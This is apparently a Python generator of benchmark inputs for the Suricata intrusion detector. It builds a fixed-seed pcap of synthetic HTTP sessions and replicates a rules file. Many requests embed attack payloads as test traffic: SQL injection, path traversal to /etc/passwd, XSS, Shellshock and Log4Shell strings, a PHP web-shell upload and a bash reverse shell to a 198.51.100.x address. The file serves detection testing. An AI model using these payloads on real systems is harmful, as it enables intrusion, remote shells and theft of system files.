# bench/consumers/suricata/gen.py: the suricata workload's inputs, from a
# fixed-seed LCG, so the bytes are the same on every machine.
#
#   python3 -I gen.py pcap SESSIONS OUT   HTTP/1.1 sessions as an Ethernet pcap
#   python3 -I gen.py rules COPIES IN OUT  IN's rules and COPIES noalert copies
#
# Each session is a full TCP connection (handshake, one request, one
# response, FIN both ways) with valid checksums. Most requests are ordinary
# traffic; the rest carry what http.rules looks for.
import re
import struct
import sys

M64 = (1 << 64) - 1
state = 20261118


def rnd(n):
    global state
    state = (state * 6364136223846793005 + 1442695040888963407) & M64
    return (state >> 33) % n


def pick(xs):
    return xs[rnd(len(xs))]


def word():
    return pick(WORDS)


def hexs(n):
    return "".join(pick("0123456789abcdef") for _ in range(n))


def b64(n):
    a = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    return "".join(pick(a) for _ in range(n))


WORDS = ("alpha bravo charlie delta echo foxtrot golf hotel india juliet kilo "
         "lima mike november oscar papa quebec romeo sierra tango uniform "
         "victor whiskey xray yankee zulu shoes books garden kitchen").split()
BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Mobile Safari/537.36",
]
TOOLS = [
    "sqlmap/1.8.4#stable (https://sqlmap.org)",
    "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000123)",
    "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)",
    "python-requests/2.32.3",
    "curl/8.10.1",
    "Java/1.8.0_412",
    "Wget/1.24.5",
]
OK_BODY = "<html><head><title>%s</title></head><body><p>%s %s %s</p></body></html>\n"


def request(i):
    """One request (bytes) and the response (bytes) the server sends."""
    ua = pick(BROWSERS)
    host = "www.example.com"
    hdrs = []
    method = "GET"
    body = ""
    server = pick(["nginx/1.27.2", "Apache/2.4.62 (Debian)", "Apache/2.4.41 (Ubuntu)"])
    status = "200 OK"
    rbody = OK_BODY % (word(), word(), word(), word())
    r = rnd(100)
    if r < 70:
        k = rnd(9)
        if k == 0:
            uri = "/index.php?id=%d&page=%s" % (rnd(5000), word())
        elif k == 1:
            uri = "/products/%s/item-%d.html" % (word(), rnd(90000))
        elif k == 2:
            uri = "/search?q=%s+%s&page=%d" % (word(), word(), rnd(20))
        elif k == 3:
            uri = "/api/v2/users/%d/orders?limit=%d&offset=%d" % (rnd(100000), 10 * rnd(10), rnd(500))
        elif k == 4:
            uri = "/static/js/app.%s.js" % hexs(8)
        elif k == 5:
            uri = "/images/%s-%d.jpg" % (word(), rnd(1000))
        elif k == 6:
            method = "POST"
            uri = "/contact.php"
            body = "name=%s&email=%s%%40example.org&message=%s+%s" % (word(), word(), word(), word())
        elif k == 7:
            method = "POST"
            uri = "/api/v1/session"
            body = '{"user":"%s","remember":true}' % word()
            hdrs.append("Content-Type: application/json")
        else:
            uri = "/wp-content/themes/%s/style.css?ver=%d.%d" % (word(), rnd(7), rnd(10))
    else:
        k = rnd(32)
        if k == 0:
            uri = "/index.php?id=%d%%20UNION%%20ALL%%20SELECT%%20user,password%%20FROM%%20users--" % rnd(100)
            rbody = "<p>You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax</p>\n"
        elif k == 1:
            uri = "/item.php?id=%d'%%20OR%%201=1--&cat=%s" % (rnd(100), word())
        elif k == 2:
            uri = "/download.php?file=../../../../etc/passwd"
            rbody = "root:x:0:0:root:/root:/bin/bash\n"
        elif k == 3:
            uri = "/search?q=%%3Cscript%%3Ealert(%d)%%3C/script%%3E" % rnd(100)
        elif k == 4:
            uri = "/comment?text=%%3Cimg%%20src=x%%20onerror=alert(%d)%%3E" % rnd(100)
        elif k == 5:
            method = "POST"
            uri = "/wp-login.php"
            body = "log=admin&pwd=%s%d&wp-submit=Log+In" % (word(), rnd(1000))
        elif k == 6:
            uri = "/wp-admin/admin-ajax.php?action=%s&img=../wp-config.php" % pick(["revslider_show_image", "duplicator_download"])
        elif k == 7:
            uri = "/shell.php?cmd=%s" % pick(["id", "whoami", "uname%20-a", "cat%20/etc/passwd"])
            rbody = "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
        elif k == 8:
            uri = "/cgi-bin/status.cgi"
            hdrs.append("Referer: () { :; }; /bin/bash -c 'cat /etc/passwd'")
        elif k == 9:
            uri = "/login?user=%s" % word()
            hdrs.append("X-Api-Version: ${jndi:ldap://203.0.113.%d:1389/a}" % rnd(250))
        elif k == 10:
            ua = TOOLS[0]
            uri = "/index.php?id=%d" % rnd(100)
        elif k == 11:
            ua = TOOLS[1]
            uri = "/%s/" % word()
            status = "404 Not Found"
        elif k == 12:
            ua = TOOLS[2]
            uri = "/default.asp"
        elif k == 13:
            ua = TOOLS[3]
            uri = "/api/v2/users/%d" % rnd(1000)
        elif k == 14:
            ua = TOOLS[4]
            uri = "/xmlrpc.php"
        elif k == 15:
            uri = "/wp-content/plugins/x/up.php?c=%s" % b64(48)
        elif k == 16:
            uri = "/track?t=%s&v=1" % hexs(80)
        elif k == 17:
            uri = "/files/%s.exe" % hexs(8)
            rbody = "MZ" + hexs(60) + "\n"
        elif k == 18:
            uri = "/wp-content/uploads/2026/11/%s.php?x=1" % word()
        elif k == 19:
            uri = "/api/v1/users/%d/tokens" % rnd(1000)
        elif k == 20:
            uri = "/files/"
            rbody = "<html><head><title>Index of /files</title></head><body><h1>Index of /files</h1></body></html>\n"
        elif k == 21:
            uri = "/report.php?year=%d" % (2000 + rnd(30))
            rbody = "<br />\n<b>Warning</b>:  mysqli_connect() expects parameter 1 to be string in <b>/var/www/html/report.php</b> on line <b>%d</b><br />\n" % rnd(300)
        elif k == 22:
            uri = "/server-status"
            server = "Apache/2.2.%d (CentOS)" % rnd(30)
        elif k == 23:
            method = "POST"
            uri = "/upload.php"
            body = "data=<?php system($_GET['c']); ?>&name=%s" % word()
        elif k == 24:
            method = "POST"
            uri = "/api/v1/run"
            body = '{"cmd":"bash -i >& /dev/tcp/198.51.100.%d/4444 0>&1"}' % rnd(250)
            hdrs.append("Content-Type: application/json")
        elif k == 25:
            uri = "/cart.php"
            hdrs.append('Cookie: cart=O:8:"stdClass":1:{s:4:"item";i:%d;}' % rnd(100))
        elif k == 26:
            uri = "/admin/"
            host = "192.168.1.%d" % (10 + rnd(4))
        elif k == 27:
            uri = "/promo/%s.html" % word()
            hdrs.append("Referer: http://cheap-%s.xyz/landing" % word())
        elif k == 28:
            ua = TOOLS[5]
            uri = "/struts2/index.action?redirect:${%%23a=%d}" % rnd(100)
        elif k == 29:
            ua = TOOLS[6]
            uri = "/tmp/%s.sh" % word()
        elif k == 30:
            uri = "/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=%s" % word()
        else:
            uri = "/phpmyadmin/scripts/setup.php"
            hdrs.append("Authorization: Basic %s" % b64(16))
            status = "500 Internal Server Error"
    if rnd(3) == 0:
        hdrs.append("Cookie: PHPSESSID=%s; _ga=GA1.2.%d.%d" % (hexs(26), rnd(10**9), rnd(10**9)))
    req = "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.8\r\n" % (method, uri, host, ua)
    for h in hdrs:
        req += h + "\r\n"
    if body:
        req += "Content-Type: application/x-www-form-urlencoded\r\n" if not any(h.startswith("Content-Type") for h in hdrs) else ""
        req += "Content-Length: %d\r\n" % len(body)
    req += "Connection: close\r\n\r\n" + body
    resp = "HTTP/1.1 %s\r\nServer: %s\r\nContent-Type: text/html\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s" % (status, server, len(rbody), rbody)
    return req.encode(), resp.encode()


def csum(b):
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def packet(src, dst, sport, dport, seq, ack, flags, payload, ipid):
    tcp = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 5 << 4, flags, 65535, 0, 0)
    pseudo = struct.pack("!4s4sBBH", src, dst, 0, 6, len(tcp) + len(payload))
    c = csum(pseudo + tcp + payload)
    tcp = tcp[:16] + struct.pack("!H", c) + tcp[18:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp) + len(payload), ipid, 0x4000, 64, 6, 0, src, dst)
    ip = ip[:10] + struct.pack("!H", csum(ip)) + ip[12:]
    eth = b"\x02\x00\x00\x00\x00\x02" + b"\x02\x00\x00\x00\x00\x01" + b"\x08\x00"
    return eth + ip + tcp + payload


def pcap(n, out):
    t = 1763424000 * 1000000
    with open(out, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))

        def emit(p):
            nonlocal t
            t += 50
            f.write(struct.pack("<IIII", t // 1000000, t % 1000000, len(p), len(p)))
            f.write(p)

        for i in range(n):
            req, resp = request(i)
            c = bytes([10, 1 + (i >> 16) % 250, (i >> 8) & 255, i & 255])
            s = bytes([192, 168, 1, 10 + i % 4])
            cp, sp = 1024 + rnd(60000), 80
            cs, ss = rnd(1 << 32), rnd(1 << 32)
            m = 0xFFFFFFFF
            A, S, P, F = 0x10, 0x02, 0x08, 0x01
            emit(packet(c, s, cp, sp, cs, 0, S, b"", 1))
            emit(packet(s, c, sp, cp, ss, (cs + 1) & m, S | A, b"", 1))
            cs, ss = (cs + 1) & m, (ss + 1) & m
            emit(packet(c, s, cp, sp, cs, ss, A, b"", 2))
            emit(packet(c, s, cp, sp, cs, ss, P | A, req, 3))
            cs = (cs + len(req)) & m
            emit(packet(s, c, sp, cp, ss, cs, A, b"", 2))
            emit(packet(s, c, sp, cp, ss, cs, P | A, resp, 3))
            ss = (ss + len(resp)) & m
            emit(packet(c, s, cp, sp, cs, ss, A, b"", 4))
            emit(packet(c, s, cp, sp, cs, ss, F | A, b"", 5))
            emit(packet(s, c, sp, cp, ss, (cs + 1) & m, F | A, b"", 4))
            emit(packet(c, s, cp, sp, (cs + 1) & m, (ss + 1) & m, A, b"", 6))


def rules(copies, src, out):
    """IN's rules, then COPIES noalert copies of each: the same buffers
    and contents, and the same pcre told apart by a (?#cN) comment, so each
    copy does its rule's matching without adding alerts."""
    base = [l for l in open(src) if l.startswith("alert ")]
    with open(out, "w") as f:
        f.writelines(base)
        for c in range(1, copies + 1):
            for j, l in enumerate(base):
                l = l.replace('pcre:"/', 'pcre:"/(?#c%d)' % c, 1)
                l = l.replace("sid:", "noalert; sid:", 1)
                l = re.sub(r"sid:\d+", "sid:%d" % (2000000 + c * 100 + j), l, count=1)
                f.write(l)


if __name__ == "__main__":
    if sys.argv[1] == "pcap":
        pcap(int(sys.argv[2]), sys.argv[3])
    elif sys.argv[1] == "rules":
        rules(int(sys.argv[2]), sys.argv[3], sys.argv[4])
    else:
        sys.exit("gen.py: pcap SESSIONS OUT | rules COPIES IN OUT")
